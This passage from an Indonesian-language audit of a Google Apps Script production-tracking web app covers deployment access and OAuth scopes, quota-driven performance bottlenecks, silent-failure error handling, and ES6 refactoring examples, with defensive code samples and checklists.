    "https://www.googleapis.com/auth/spreadsheets.currentonly"
  ],
  "webapp": {
    "executeAs": "USER_DEPLOYING",
    "access": "DOMAIN"
  }
}
```

Jika project adalah **standalone** atau `SPREADSHEET_ID` diisi lalu memakai `openById()`, ganti scope pertama menjadi:

```json
"https://www.googleapis.com/auth/spreadsheets"
```

**Peringatan saat mengubah scope:**

- Menambahkan `oauthScopes` eksplisit **menggantikan** auto-detection. Uji di salinan project, bukan langsung di produksi.
- Perubahan scope dapat memaksa re-authorization dan membuat deployment lama gagal.
- Verifikasi hasilnya di **Project Settings → Project OAuth Scopes**; jangan hanya mengandalkan manifest.
- Jika `spreadsheets.currentonly` dipakai, pastikan script benar-benar bound dan tidak pernah memanggil `openById()` ke spreadsheet lain.
- Jangan menambahkan `script.container.ui` “untuk aman”; scope itu meminta izin menampilkan UI di aplikasi Google dan tidak diperlukan untuk web app mandiri.

### 6.5 Hubungan dengan `Session.getActiveUser()`

Saat ini aplikasi **tidak** memakai identitas Google untuk otorisasi. Ini keputusan desain yang valid untuk multi-role internal, tetapi menghilangkan lapisan pertahanan yang murah:

- Dengan `access: DOMAIN`, Apps Script sudah memastikan hanya user domain yang bisa membuka halaman.
- Kode bisa memanggil `Session.getActiveUser().getEmail()` dan mencocokkannya dengan kolom `EMAIL` di `USERS` sebagai **additional check**, bukan pengganti token.
- Jika email Google tidak cocok dengan user aplikasi, tolak request meskipun token valid. Ini mempersempit dampak token yang dicuri.
- Memerlukan scope `userinfo.email`, dan tidak berfungsi pada `ANYONE_ANONYMOUS`.
- Untuk `USER_DEPLOYING`, `Session.getActiveUser()` mengembalikan user yang mengakses web app, sedangkan `getEffectiveUser()` mengembalikan owner. Uji perilakunya di deployment nyata sebelum mengandalkannya.

### 6.6 Checklist deployment

- [ ] Ubah `access` ke `DOMAIN` atau `MYSELF`; jangan biarkan `ANYONE`.
- [ ] Hapus `.setXFrameOptionsMode(HtmlService.XFrameOptionsMode.ALLOWALL)`; gunakan default/SAMEORIGIN, atau `DENY` jika tidak perlu di-embed.
- [ ] Tambahkan `oauthScopes` eksplisit dan verifikasi di Project Settings.
- [ ] Pisahkan project/sheet **dev**, **staging**, dan **production**.
- [ ] Gunakan deployment versioned; jangan mengandalkan `/dev` untuk produksi.
- [ ] Catat dan revoke deployment lama yang tidak dipakai.
- [ ] Uji dengan akun Google di luar domain (harus ditolak) dan dengan akun domain (harus diterima).
- [ ] Uji akses tanpa login (harus ditolak).
- [ ] Pastikan URL `/exec` tidak ditempel di dokumen publik, chat, atau tiket.
- [ ] Simpan `.clasprc.json` dan kredensial clasp di luar repo; `scriptId` boleh diketahui, tetapi tetap perlakukan sebagai identitas project.

---

## 7. Performa dan Kuota

### 7.1 Ringkasan

**Tidak ada `UrlFetchApp` sama sekali** di project ini. Jadi kelambatan bukan disebabkan URL Fetch atau API eksternal. Bottleneck utama adalah:

1. **Full-sheet read** berulang pada setiap request dan polling.
2. **Per-cell write + `SpreadsheetApp.flush()`** pada setiap update.
3. **Loop yang memanggil `updateRow()` per baris**.
4. **Polling 5 detik per client** yang, karena `USER_DEPLOYING`, semuanya memakai kuota dan batas eksekusi owner yang sama.
5. **Cache yang menyimpan seluruh daftar WO** dan berisiko melewati batas 100 KB per key.

### 7.2 Kuota dan batas yang relevan

Angka berikut adalah kuota resmi Apps Script saat audit (consumer / Workspace). Kuota dapat berubah sewaktu-waktu.

| Batas | Nilai | Implikasi untuk aplikasi ini |
|---|---:|---|
| Runtime per eksekusi | 6 menit | Full scan + update per sel pada data besar bisa mendekati/melampaui batas. |
| Eksekusi simultan per user | 30 | Karena `USER_DEPLOYING`, semua operator berbagi 30 slot owner. |
| Eksekusi simultan per script | 1.000 | Bukan bottleneck utama pada skala kecil, tetapi tetap ada. |
| `google.script.run` concurrent calls per halaman | 10 | Request ke-11 menunggu; ini batas per halaman, bukan pengganti kuota server. |
| URL Fetch calls | 20.000/hari (consumer), 100.000/hari (Workspace) | **Tidak relevan** — tidak ada `UrlFetchApp`. |
| Cache per key | 100 KB | `WO_MASTER` yang di-cache sebagai JSON bisa melewati batas ini. |
| Jumlah item cache | 1.000 | Jika lebih, cache membuang item yang paling jauh dari expiry. |
| TTL cache maksimum | 6 jam (21.600 detik) | `CACHE_TTL` memakai 6 jam; data bisa stale. |
| Trigger runtime total | 90 menit/hari (consumer), 6 jam/hari (Workspace) | Saat ini tidak ada trigger; relevan jika nanti menambah auto-sync. |
| Batas sel spreadsheet | 10 juta sel | `PRODUCTION_LOG` tumbuh satu baris per ULL; pada volume tinggi, full scan makin mahal. |

Sumber: dokumentasi resmi Google Apps Script **Quotas**, **CacheService**, dan **google.script.run**.

### 7.3 Peta bottleneck

| # | Lokasi | Pola | Kompleksitas | Dampak |
|---|---|---|---|---|
| P-01 | `Database.js:55-64` | `getSheetData()` membaca seluruh used range, semua kolom, tanpa filter | O(rows × cols) per panggilan | Setiap request yang “butuh satu baris” tetap membaca seluruh sheet. |
| P-02 | `Production.js:11-49` | `getActiveProduction()` memindai seluruh `PRODUCTION_RUN` dari belakang | O(rows) per request | Dipanggil oleh dashboard, ULL control, history, process ULL, dan polling. |
| P-03 | `Dashboard.js:34-44` | `getDashboardData()` membaca `WO_MASTER` langsung, melewati cache, lalu loop mencari WO | O(rows) per polling | Setiap perubahan versi memicu seluruh client membaca ulang `WO_MASTER`. |
| P-04 | `Dashboard.js:140-161` | `getRegularProcessData()` membaca seluruh `PRODUCTION_LOG` lalu memfilter per baris | O(log rows) per request | Operator dashboard membaca seluruh log hanya untuk menghitung hari ini dan jam ini. |
| P-05 | `WOMaster.js:409-473` | `syncWOActuals()` membaca `WO_MASTER`, `PRODUCTION_LOG`, dan `ARCHIVE_LOG`; menjumlah semua log untuk satu WO | O(WO rows + log rows + archive rows) | Dipanggil dari `reconcileGhostProductions()` di dalam loop; bisa menjadi O(ghost × log rows). |
| P-06 | `Status.js:119-135` | `finalizeHistorySummaryStatus()` memanggil `updateRow()` di dalam loop untuk setiap baris `Running` | O(matches × columns × write) | Setiap `updateRow()` melakukan `setValue()` per kolom + `flush()`. |
| P-07 | `Database.js:84-101` | `updateRow()` menulis satu sel per key, lalu `flush()` | O(columns) write + 1 flush | Satu update 5 kolom = 5 `setValue` + flush; jika dipanggil 100 kali = 500 write + 100 flush. |
| P-08 | `Database.js:66-72` | `appendRow()` memanggil `flush()` setiap baris | 1 write + 1 flush per baris | Audit log, status log, dan production run memicu flush berlebihan. |
| P-09 | `History.js:10-72`, `191-294`, `303-...` | History dan chart membaca seluruh `PRODUCTION_LOG`, lalu filter/sort/group di memori | O(log rows) per request | Setiap buka halaman history atau ganti filter memindai seluruh log. |
| P-10 | `History.js:93-188` | `getWOHistory()` membaca `WO_MASTER` + seluruh `PRODUCTION_RUN`, lalu filter di memori | O(WO rows + run rows) per request | Pagination hanya dilakukan setelah semua data diambil. |
| P-11 | `ULLcontrol.js:18-34` | `getULLControlData()` membaca seluruh `ULL_CONTROL_LOG` lalu filter per `RUNNING_ID` | O(log rows) per refresh | History ULL membaca semua run, bukan hanya run aktif. |
| P-12 | `Menu.js:202-210` | Arsip menyalin dengan `setValues()` lalu `deleteRow()` per baris | O(archive rows) delete calls | Semakin banyak log lama, semakin lama dan semakin besar risiko timeout. |
| P-13 | `WOMaster.js:13-37` | Cache seluruh `WO_MASTER` sebagai satu JSON, TTL 60 detik | O(WO rows) serialization + 100 KB limit | Jika daftar WO besar, `cache.put()` bisa gagal dan `getWOMasterData()` ikut gagal. |
| P-14 | `CommonJS.html:253-286` | Polling 5 detik; idle 15 detik setelah 60 detik | O(clients × 12-20 request/menit) | Dengan 10 client, 120-200 request/menit; setiap perubahan versi memicu fetch dashboard tambahan. |
| P-15 | `Cache.js:59-79` | `checkDataVersion()` hanya membaca cache | O(1) | Positif: murah dan tidak menyentuh spreadsheet. Tetap ada batas 30 eksekusi simultan. |

### 7.4 Estimasi dampak

Contoh kasar untuk `PRODUCTION_LOG` 50.000 baris × 13 kolom:

- Satu `getSheetData(PRODUCTION_LOG)` membaca **650.000 sel**.
- `getRegularProcessData()` membaca seluruh log itu untuk menghitung satu hari dan satu jam.
- `syncWOActuals()` membaca seluruh log itu untuk menjumlah satu WO, dan bisa dipanggil berkali-kali dari `reconcileGhostProductions()`.
- `getDailyHistory()`, `getOverallHistory()`, dan `getChartData()` masing-masing membaca ulang seluruh log.
- Jika 10 operator membuka dashboard dan satu operator memproses ULL, versi data berubah; dalam 5 detik berikutnya, 10 dashboard dapat memanggil `getDashboardData()` hampir bersamaan. Karena `USER_DEPLOYING`, semuanya masuk ke 30 slot eksekusi owner.

Pada 500.000 baris, satu panggilan membaca 6,5 juta sel. Ini bukan hanya lambat; ia mendekati batas 6 menit, memori, dan kuota baca spreadsheet. Solusi utamanya bukan “tambah `CacheService` di mana-mana”, tetapi **berhenti membaca seluruh tabel untuk satu pertanyaan**.

### 7.5 Rekomendasi performa

**Prioritas 1 — hilangkan full scan pada jalur panas**

1. **Simpan pointer produksi aktif di `CONFIG`.**
   - Saat `startProduction`, tulis `ACTIVE_RUN_ID` dan `ACTIVE_RUN_ROW`.
   - Saat `endShift`/`completeWO`/`changeModel`, kosongkan pointer.
   - `getActiveProduction()` cukup membaca satu baris berdasarkan pointer, bukan memindai `PRODUCTION_RUN`.
   - Sediakan job rekonsiliasi untuk memperbaiki pointer jika tidak konsisten.

2. **Hitung total WO secara inkremental.**
   - Saat `processULL`, tambahkan `qty` ke `WO_MASTER.ACTUAL_BOX` dan `ACTUAL_ULL` dalam operasi yang sama dengan penulisan log.
   - Jangan panggil `syncWOActuals()` yang menjumlah seluruh log setiap kali.
   - Jika perlu rekonsiliasi, jalankan sebagai menu admin terjadwal, bukan di jalur request.
   - Ini juga menghilangkan double-count `PRODUCTION_LOG` + `ARCHIVE_LOG` (H-11).

3. **Gunakan `HISTORY_SUMMARY` untuk halaman overall.**
   - `getOverallHistory()` sudah membaca `HISTORY_SUMMARY`; pertahankan itu.
   - Jangan fallback ke `PRODUCTION_LOG` untuk laporan agregat.
   - Tambahkan index sederhana: kolom `DATE`, `WEEK`, `WO_NUMBER` yang sudah terurut, atau sheet ringkasan per hari.

4. **Paginasi di server, bukan di client.**
   - `getWOHistory()` dan `getDailyHistory()` saat ini mengambil semua lalu `slice()`.
   - Gunakan `getRange(startRow, 1, pageSize, lastCol)` setelah menentukan rentang baris dari index/date.
   - Untuk filter teks, pertimbangkan `TextFinder` atau precomputed search column (mis. `WO_NUMBER + ARTICLE_NAME` lower-case).

5. **Hindari membaca `WO_MASTER` di setiap polling.**
   - `getDashboardData()` bisa memakai cache `WO_MASTER` yang sudah ada, atau cukup memakai data `PRODUCTION_RUN` + pointer.
   - Cache `WO_MASTER` dengan TTL pendek (60 detik) dan invalidasi eksplisit setiap kali WO berubah.

**Prioritas 2 — batch write**

6. **`updateRow()` sekali tulis, bukan per sel.**
   - Baca baris sekali dengan `getRange(row, 1, 1, lastCol).getValues()`.
   - Ubah kolom yang perlu di memori.
   - Tulis kembali dengan satu `setValues([row])`.
   - Jangan panggil `flush()` di setiap update; Apps Script akan commit di akhir eksekusi. `flush()` hanya perlu jika langsung membaca ulang nilai yang baru ditulis dalam eksekusi yang sama.
   - Jika khawatir menimpa formula, gunakan `getFormulas()`/`getValues()` secara hati-hati atau update hanya blok kolom yang berisi nilai.

7. **`finalizeHistorySummaryStatus()` kumpulkan indeks, lalu satu kali update.**
   - Karena yang diubah hanya satu kolom (`STATUS`), kumpulkan baris yang cocok, lalu tulis satu range vertikal dengan `setValues()`.
   - Jika baris tidak contiguous, kelompokkan menjadi blok-blok dan tulis per blok.

8. **`appendRow()` untuk audit log diganti `appendRows()` batch.**
   - Kumpulkan audit entry dalam array, tulis sekali di akhir operasi.
   - Jika audit harus segera terlihat, tetap batch per request, bukan per baris.

9. **Arsip log memakai operasi batch.**
   - Salin dengan satu `setValues()` (sudah).
   - Hapus dengan `deleteRows()` per blok contiguous, bukan `deleteRow()` per baris.
   - Bungkus dengan `withLock()` dan verifikasi jumlah baris sebelum menghapus.

**Prioritas 3 — kurangi polling dan kuota**

10. **Naikkan interval dasar.**
    - 5 detik terlalu agresif untuk spreadsheet-backed app.
    - Gunakan 15-30 detik saat aktif, 60 detik saat idle, dan backoff eksponensial saat error.
    - Hentikan polling saat tab tidak terlihat (`document.visibilityState`), lanjutkan saat visible.
    - Tambahkan jitter acak 0-3 detik agar semua client tidak memukul server bersamaan.

11. **Gabungkan data yang dibutuhkan.**
    - `checkDataVersion()` bisa mengembalikan versi + ringkasan produksi aktif yang kecil, sehingga client tidak perlu langsung memanggil `getDashboardData()` jika hanya butuh status.
    - Namun jangan mengembalikan seluruh log; batasi payload.

12. **Cache yang sadar batas.**
    - Jangan cache seluruh `WO_MASTER` jika bisa melewati 100 KB.
    - Cache per halaman/chunk, atau cache hanya `id → {woNumber, status, actualBox}`.
    - Bungkus `cache.put()` dengan `try/catch`; jika gagal, fallback ke baca sheet dan catat warning, jangan biarkan seluruh fungsi gagal.

13. **Perkecil critical section lock.**
    - `withLock()` saat ini membungkus operasi yang membaca banyak sheet dan memanggil `syncWOActuals()` di dalam loop.
    - Lakukan validasi dan komputasi di luar lock bila memungkinkan; masuk lock hanya untuk read-check-write yang singkat.
    - Untuk operasi berat (arsip, migrasi, rekonsiliasi), sediakan menu admin terpisah dan tampilkan progress.

14. **Pantau performa.**
    - Catat durasi tiap endpoint ke `PERF_LOG` (timestamp, nama fungsi, durasi, jumlah baris, user).
    - Alert jika p95 > 5 detik atau ada `Exceeded maximum execution time`.
    - Ukur jumlah eksekusi simultan di Apps Script dashboard.

### 7.6 Contoh before/after batch update

**Before — `Database.js:84-101`:**

```js
function updateRow(sheetName, rowIndexZeroBased, updatesMap) {
  const sheet = getSheet(sheetName);
  if (!sheet) return;

  const actualRow = rowIndexZeroBased + 2;
  Object.keys(updatesMap).forEach(function (key) {
    const colIndex = parseInt(key, 10);
    sheet.getRange(actualRow, colIndex + 1).setValue(updatesMap[key]);
  });
  SpreadsheetApp.flush();
}
```

**After — satu kali baca, satu kali tulis, tanpa flush:**

```js
function updateRow_(sheetName, rowIndexZeroBased, updatesMap) {
  const sheet = requireSheet_(sheetName);
  const actualRow = rowIndexZeroBased + 2;
  const lastCol = sheet.getLastColumn();
  if (lastCol === 0) throw new Error('Sheet kosong: ' + sheetName);

  const range = sheet.getRange(actualRow, 1, 1, lastCol);
  const row = range.getValues()[0];

  Object.keys(updatesMap).forEach(function (key) {
    const colIndex = parseInt(key, 10);
    if (!Number.isInteger(colIndex) || colIndex < 0 || colIndex >= lastCol) {
      throw new Error('Kolom tidak valid: ' + key);
    }
    row[colIndex] = updatesMap[key];
  });

  range.setValues([row]);
}
```

Catatan: contoh ini menimpa seluruh baris dengan nilai. Jika baris mengandung formula yang harus dipertahankan, gunakan `getFormulas()` dan hanya ganti sel yang memang bukan formula, atau tulis blok kolom yang contiguous dengan `setValues()`.

---

## 8. Error Handling dan Silent Failure

### 8.1 Prinsip yang disarankan

- **Write harus fail loud.** Jika data produksi, user, atau audit gagal ditulis, caller tidak boleh menerima `{ success: true }`.
- **Read boleh fail soft, tetapi harus terlihat.** Jika sheet opsional tidak ada, kembalikan default yang eksplisit dan catat warning; jangan samakan “sheet tidak ada” dengan “data kosong”.
- **Audit log tidak boleh hilang diam-diam.** Untuk aksi keamanan (login, perubahan password, koreksi, perubahan status), kegagalan audit harus minimal tercatat di Stackdriver dan, jika perlu, menggagalkan aksi.
- **Bedakan error yang diharapkan dan tidak.** `ValidationError`, `NotFoundError`, `ConflictError`, `QuotaError` perlu pesan yang berbeda; jangan semua menjadi `Error` generik.
- **Jangan bocorkan detail internal ke client.** Kembalikan pesan ramah + `errorId`; detail lengkap masuk log server.
- **Selalu lepas lock di `finally`.** `withLock()` sudah melakukannya; pertahankan pola ini.
- **Idempotensi untuk operasi tulis.** Gunakan `requestId` yang benar-benar dicek dan disimpan, bukan hanya di-cache 60 detik.

### 8.2 Temuan pola silent failure

| # | Lokasi | Bukti | Dampak |
|---|---|---|---|
| E-01 | `Database.js:55-64` | `if (!sheet) return [];` | Sheet hilang diperlakukan seperti sheet kosong. Dashboard bisa menampilkan 0, history kosong, dan produksi dianggap tidak ada. |
| E-02 | `Database.js:66-72` | `if (sheet) { ... }` tanpa `else` | `appendRow()` tidak menulis apa pun dan tidak melempar error. Audit log, status log, dan production log bisa hilang tanpa jejak. |
| E-03 | `Database.js:74-82` | `if (sheet) { ... }` tanpa `else` | `appendRows()` sama; seluruh batch log bisa hilang. |
| E-04 | `Database.js:84-86` | `if (!sheet) return;` | `updateRow()` melaporkan sukses palsu; caller mengira status/total sudah berubah. |
| E-05 | `Security.js:46-65` | `catch(e) { /* Ignore logging errors */ }` | Kegagalan audit operasional tidak terlihat. Jika `AUDIT_LOG` hilang, semua aksi tetap berjalan tanpa jejak. |
| E-06 | `Security.js:71-90` | `catch(e) { /* Ignore logging errors */ }` | Login sukses/gagal, logout, dan perubahan password bisa tidak tercatat. Ini melemahkan investigasi insiden. |
| E-07 | `Utils.js:25-32` | `catch (e) { return ''; }` | Tanggal invalid menjadi string kosong. Perbandingan tanggal, sorting, dan laporan bisa salah tanpa error. |
| E-08 | `WOMaster.js:438-448` | `catch (e) { /* ARCHIVE_LOG might not exist yet */ }` | Jika `ARCHIVE_LOG` ada tetapi gagal dibaca (izin, transient, header berubah), actuals dihitung kurang dan status WO bisa salah. |
| E-09 | `Cache.js:27-32` | `catch (e) { return cached; }` | Nilai cache yang bukan JSON dikembalikan sebagai string; tipe data tidak konsisten dan bisa memicu bug di caller. |
| E-10 | `Cache.js:40-47` | `cache.put()` tanpa `try/catch` | Jika value >100 KB atau cache error, seluruh request gagal, bukan fallback ke sheet. |
| E-11 | `Database.js:155-167` | `waitLock(30000)` lalu `throw` generik | Tidak ada retry/backoff; client hanya melihat “sistem sibuk”. |
| E-12 | `Database.js:84-101` | `updateRow()` pada sheet kosong | `lastRow === 0` membuat pengecekan batas lolos, lalu menulis ke baris 2 tanpa header. Data menjadi tidak konsisten. |
| E-13 | `Production.js` / `ULLcontrol.js` | `appendRows()` lalu `updateRow()` pada dua sheet berbeda | Tidak ada transaksi. Jika update total gagal setelah log masuk, total dan log tidak sinkron. |
| E-14 | `CommonJS.html:133-135` | `reject(new Error('Server ' + functionName + ': ' + message))` | Pesan error internal (nama sheet, detail server) ditampilkan ke user. Bisa membantu attacker dan membingungkan operator. |
| E-15 | `CommonJS.html:319-367` | Polling error hanya `console.warn` | Client tetap mencoba, tetapi tidak ada backoff; jika server down, request terus membanjiri. |

### 8.3 Pola pengganti yang disarankan

**1. `requireSheet_()` yang gagal keras**

```js
function requireSheet_(sheetName) {
  const ss = getSpreadsheet();
  if (!ss) {
    throw new Error('Spreadsheet tidak tersedia. Periksa SPREADSHEET_ID atau binding script.');
  }
  const sheet = ss.getSheetByName(sheetName);
  if (!sheet) {
    throw new Error('Sheet tidak ditemukan: ' + sheetName);
  }
  return sheet;
}
```

Gunakan ini untuk semua operasi tulis dan untuk read yang datanya wajib ada. Untuk sheet opsional (mis. `ARCHIVE_LOG`), gunakan `getSheetOrNull_()` dan catat warning, jangan menelan error secara umum.

**2. Verifikasi hasil tulis**

```js
function appendRow_(sheetName, rowData) {
  const sheet = requireSheet_(sheetName);
  const before = sheet.getLastRow();
  sheet.appendRow(rowData);
  const after = sheet.getLastRow();
  if (after !== before + 1) {
    throw new Error('Gagal menambah baris ke ' + sheetName);
  }
}
```

Verifikasi ini tidak menggantikan transaksi, tetapi mendeteksi silent failure yang paling umum.

**3. Audit fallback**

```js
function logAction_(user, action, details, requestId) {
  try {
    appendRow_(SHEET_NAMES.AUDIT_LOG, [
      generateId_('AUD'), getNow(), user ? user.userId : 'SYSTEM',
      user ? user.userName : 'SYSTEM', user ? user.role : 'SYSTEM',
      action, details, requestId || ''
    ]);
  } catch (e) {
    console.error('AUDIT_WRITE_FAILED', {
      action: action,
      userId: user ? user.userId : 'SYSTEM',
      error: e.message
    });
    // Untuk aksi kritis, lempar error agar caller tahu audit gagal.
    if (isCriticalAction_(action)) throw e;
  }
}
```

**4. Error terstruktur dan correlation ID**

```js
class AppError extends Error {
  constructor(code, message, cause) {
    super(message);
    this.name = 'AppError';
    this.code = code;
    this.cause = cause;
  }
}

function withErrorContext_(code, message, fn) {
  try {
    return fn();
  } catch (e) {
    const errorId = Utilities.getUuid();
    console.error(code, errorId, e && e.stack ? e.stack : e);
    throw new AppError(code, message + ' (ref: ' + errorId + ')', e);
  }
}
```

Client hanya menampilkan `error.message` yang sudah aman; detail lengkap ada di Stackdriver dengan `errorId`.

**5. Idempotensi dan atomicity**

- Untuk `processULL`, tulis `REQUEST_ID` unik di setiap baris log dan cek duplikat sebelum menulis.
- Setelah menulis log, hitung ulang total dari log untuk run tersebut **di dalam lock yang sama**, atau gunakan pola write-ahead: tulis log dulu, lalu update total; jika update gagal, jalankan rekonsiliasi saat startup/end shift.
- Jangan mengandalkan `CacheService` sebagai satu-satunya penjaga idempotensi; cache bisa evict sebelum TTL.
- Untuk operasi multi-sheet, buat **reconciliation job** yang membandingkan total `PRODUCTION_RUN` dengan agregat `PRODUCTION_LOG` dan memperbaiki selisihnya.

**6. Lock dengan retry**

```js
function withLock_(callback) {
  const lock = LockService.getScriptLock();
  try {
    lock.waitLock(30000);
  } catch (e) {
    throw new AppError('LOCK_TIMEOUT', 'Sistem sedang sibuk. Coba lagi beberapa detik.');
  }
  try {
    return callback();
  } finally {
    lock.releaseLock();
  }
}
```

Untuk request user, pertimbangkan `tryLock(5000)` + pesan “sibuk” daripada menunggu 30 detik; untuk job admin, gunakan wait lebih panjang.

### 8.4 Checklist error handling

- [ ] Tidak ada `catch` kosong; setiap catch minimal `console.error` dengan konteks.
- [ ] Semua operasi tulis memakai `requireSheet_()` dan verifikasi hasil.
- [ ] `getSheetData()` membedakan sheet hilang vs kosong.
- [ ] Audit log kritis tidak di-swallow.
- [ ] Client tidak menampilkan stack trace/nama sheet.
- [ ] Semua error yang dikembalikan ke client punya kode + pesan aman.
- [ ] Polling memiliki backoff dan berhenti saat tab hidden.
- [ ] Lock selalu dilepas di `finally`.
- [ ] Ada rekonsiliasi untuk data yang tersebar di beberapa sheet.

## 9. Refactoring ES6+ dan Struktur Kode

### 9.1 Batasan runtime yang perlu diingat

- Apps Script **tidak mendukung `import`/`export`** seperti Node.js. Semua file `.js` digabung dalam satu global scope per project.
- Hanya **fungsi top-level** yang dapat dipanggil `google.script.run`; fungsi di dalam object/IIFE tidak terlihat.
- Fungsi dengan nama berakhiran `_` dianggap private oleh `google.script.run`, tetapi **bukan** batas keamanan terhadap editor script atau eksekusi manual.
- `Date`, `Function`, dan DOM element tidak boleh dikirim/dikembalikan melalui `google.script.run`.
- V8 mendukung `const`/`let`, arrow function, template literal, destructuring, default parameter, `Map`/`Set`, class, dan `async/await` di client. Hindari fitur yang terlalu baru tanpa uji di runtime target.

### 9.2 Quick wins

| Pola lama | Perbaikan | Contoh lokasi |
|---|---|---|
| `var` | `const`/`let` | `History.js:491,498`, `ULLControl.html:278-328` |
| Loop manual untuk mencari satu item | `Array.prototype.find` / `Map` | `Auth.js:28-41`, `Dashboard.js:36-44` |
| Callback `function` panjang | Arrow function bila tidak butuh `this` | `History.js`, `WOMaster.js` |
| String concatenation | Template literal | `Security.js:19`, `Production.js:66` |
| Cek `null`/`undefined` berlapis | Optional chaining/nullish coalescing (setelah diuji) | `CommonJS.html`, `Dashboard*.html` |
| Object literal berulang | Object shorthand + `Object.freeze` | `SHEET_NAMES`, `COLS` |
| `for...in` pada array/object | `Object.entries`, `for...of` | `History.js:491` |
| Angka ajaib | Konstanta bernama | `Security.js:97` (1000 iterasi), `Auth.js:19` (5 percobaan) |
| Error string generik | Class `AppError` dengan `code` | `Security.js`, `Database.js` |
| Date object lintas RPC | ISO string di boundary | `WOMaster.js:32`, `History.js:157` |

### 9.3 Contoh refactor

**A. Login: cari user dengan `find`, verifikasi password sebelum membocorkan status**

```js
// Auth.js — versi ringkas
function doLogin(email, password, requiredRole) {
  email = sanitize(email).toLowerCase();
  password = String(password || '');
  if (!email || !password) throw new Error('Email dan password wajib diisi.');

  const failKey = 'LOGIN_FAIL_' + email.replace(/[^a-z0-9]/gi, '_');
  const failCount = parseInt(getCache(failKey) || '0', 10);
  if (failCount >= MAX_LOGIN_FAILURES) {
    throw new Error('Akun sementara dikunci. Coba lagi setelah 15 menit.');
  }

  const users = getSheetData(SHEET_NAMES.USERS);
  const C = COLS.USERS;
  const row = users.find(function (u) {
    return String(u[C.EMAIL]).toLowerCase() === email;
  });

  // Selalu jalankan hash, atau gunakan dummy hash, agar waktu respons tidak
  // membedakan email terdaftar dan tidak terdaftar.
  const salt = row ? row[C.SALT] : DUMMY_SALT;
  const expectedHash = row ? row[C.PASSWORD_HASH] : DUMMY_HASH;
  const inputHash = hashPassword(password, salt);

  if (!row || inputHash !== expectedHash) {
    setCache(failKey, String(failCount + 1), 900);
    logAuthAction(row ? toUser_(row) : null, 'LOGIN_FAILED', 'Kredensial salah');
    throw new Error('Email atau password salah.');
  }

  // Baru setelah password valid, cek status dan role.
  if (String(row[C.STATUS]).toUpperCase() !== 'ACTIVE') {
    logAuthAction(toUser_(row), 'LOGIN_FAILED', 'User inactive');
    throw new Error('Email atau password salah.');
  }
  if (requiredRole && String(row[C.ROLE]).toUpperCase() !== requiredRole.toUpperCase()) {
    logAuthAction(toUser_(row), 'LOGIN_FAILED', 'Role mismatch');
    throw new Error('Email atau password salah.');
  }

  removeCache(failKey);
  const session = createSession_(toUser_(row));
  logAuthAction(toUser_(row), 'LOGIN', 'Berhasil login');
  return { success: true, user: session };
}
```

Catatan: pesan untuk akun nonaktif/role salah sengaja disamakan dengan kredensial salah. Log internal tetap mencatat alasan sebenarnya untuk admin.

**B. `updateRow` batch (lihat juga 7.6)**

```js
function updateRow_(sheetName, rowIndexZeroBased, updatesMap) {
  const sheet = requireSheet_(sheetName);
  const actualRow = rowIndexZeroBased + 2;
  const lastCol = sheet.getLastColumn();
  const range = sheet.getRange(actualRow, 1, 1, lastCol);
  const row = range.getValues()[0];

  for (const [key, value] of Object.entries(updatesMap)) {
    const col = Number.parseInt(key, 10);
    if (!Number.isInteger(col) || col < 0 || col >= lastCol) {
      throw new AppError('INVALID_COLUMN', 'Kolom tidak valid: ' + key);
    }
    row[col] = value;
  }
  range.setValues([row]);
}
```

**C. `syncWOActuals`: agregasi satu kali, bukan tiga scan bersarang**

```js
function aggregateLogsByWo_(woNumber) {
  const totals = { box: 0, ull: 0 };
  const LC = COLS.PRODUCTION_LOG;
  const logs = getSheetData(SHEET_NAMES.PRODUCTION_LOG);

  for (const row of logs) {
    if (String(row[LC.WO_NUMBER]).trim() !== woNumber) continue;
    totals.box += toNumber(row[LC.QTY]);
    totals.ull += 1;
  }
  return totals;
}
```

Jika `ARCHIVE_LOG` diperlukan, gabungkan sumbernya dalam satu fungsi:

```js
function getLogRowsForWo_(woNumber) {
  const rows = [];
  [SHEET_NAMES.PRODUCTION_LOG, 'ARCHIVE_LOG'].forEach(function (name) {
    const sheet = getSheetOrNull_(name);
    if (!sheet) return;
    const data = getSheetData(name);
    const LC = COLS.PRODUCTION_LOG;
    for (const row of data) {
      if (String(row[LC.WO_NUMBER]).trim() === woNumber) rows.push(row);
    }
  });
  return rows;
}
```

Namun solusi yang lebih baik adalah **tidak menjumlah log setiap request**; simpan total inkremental di `WO_MASTER` (lihat 7.5).

**D. API surface: satu pintu publik, sisanya private**

```js
// Api.js — hanya fungsi di file ini yang boleh publik.
function apiLogin(email, password, role) {
  return AuthService.login_(email, password, role);
}

function apiStartProduction(token, requestId, input) {
  return ProductionService.start_(token, requestId, input);
}

function apiGetDashboard(token) {
  return DashboardService.get_(token);
}
```

Semua helper teknis diberi suffix `_`:

```js
function getSheetData_(name) { ... }
function createSession_(user) { ... }
function setCache_(key, value, ttl) { ... }
```

Dengan pola ini, `google.script.run.getSheetData` dan `google.script.run.createSession` gagal karena fungsinya tidak terlihat. Pastikan juga tidak ada alias publik yang tidak sengaja:

```js
// Jangan lakukan ini:
const getSheetData = getSheetData_;
```

**E. Error class**

```js
class AppError extends Error {
  constructor(code, message, cause) {
    super(message);
    this.name = 'AppError';
    this.code = code;
    this.cause = cause;
  }
}

function validationError_(message) {
  return new AppError('VALIDATION', message);
}
```

**F. Date di boundary**

```js
// Salah: Date bisa ditolak google.script.run
return { createdAt: row[C.CREATED_AT] };

// Benar: kirim string ISO
return { createdAt: formatIso_(row[C.CREATED_AT]) };

function formatIso_(value) {
  if (value instanceof Date && !isNaN(value.getTime())) return value.toISOString();
  return String(value || '');
}
```

### 9.4 Static allowlist test

Tambahkan tes Node sederhana yang dijalankan sebelum `clasp push`. Tes ini tidak membutuhkan runtime Apps Script dan langsung menangkap fungsi internal yang tidak sengaja terekpos.

```js
// tools/check-public-api.js
const fs = require('fs');
const path = require('path');

// Hanya fungsi yang memang dipanggil client.
const PUBLIC_API = new Set([
  'doGet',
  'doLogin',
  'doLogout',
  'checkDataVersion',
  'getDashboardData',
  'getOperatorDashboard',
  'getRegularProcessData',
  'getDailyHistory',
  'getWOHistory',
  'getControlInputHistory',
  'getOverallHistory',
  'getChartData',
  'getArticlesList',
  'getWOList',
  'searchWO',
  'registerWO',
  'updateWO',
  'deleteWO',
  'startProduction',
  'endShift',
  'completeWO',
  'changeModel',
  'changeProductionStatus',
  'getULLControlData',
  'processULL',
  'addULL',
  'reprocessULL',
  'correctULL',
  'changeUserPassword'
]);

const files = fs.readdirSync(__dirname + '/..')
  .filter((f) => f.endsWith('.js'));

const unexpected = [];
for (const file of files) {
